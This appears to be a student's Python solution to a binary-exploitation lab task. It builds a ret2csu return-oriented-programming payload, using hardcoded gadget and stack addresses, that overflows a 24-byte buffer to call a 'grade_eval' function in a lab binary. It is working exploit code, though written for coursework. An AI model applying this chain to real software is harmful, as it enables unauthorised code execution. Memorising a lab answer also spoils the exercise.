#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
import struct

csu_pop_addr  = 0x401a2a  # 零件1
csu_call_addr = 0x401a10    # 零件2
grade_eval_addr = 0x401978   # 目标函数

ret_addr = 0x401a34 # 对齐栈


stack_addr = 0x7fffffffd190


payload = b'A' * 24      

payload += struct.pack('<Q', ret_addr) 

payload += struct.pack('<Q', csu_pop_addr)
payload += struct.pack('<Q', 0)              
payload += struct.pack('<Q', 1)       
payload += struct.pack('<Q', stack_addr + 96)
# 缓冲区(24) + pop_addr(8) + rbx(8) + rbp(8) + r12(8) + r13(8) + r14(8) + r15(8) + call_addr(8) = 88字节 
payload += struct.pack('<Q', 4)         
payload += struct.pack('<Q', 0)           
payload += struct.pack('<Q', 0)    

payload += struct.pack('<Q', csu_call_addr)

payload += struct.pack('<Q', grade_eval_addr)

# CSU gadget 执行完函数调用后，需要清理栈
payload += struct.pack('<Q', 0)  # rbx
payload += struct.pack('<Q', 0)  # rbp
payload += struct.pack('<Q', 0)  # r12
payload += struct.pack('<Q', 0)  # r13
payload += struct.pack('<Q', 0)  # r14
payload += struct.pack('<Q', 0)  # r15

payload += struct.pack('<Q', ret_addr)
payload += struct.pack('<Q', 0x4019b4)

sys.stdout.buffer.write(payload)

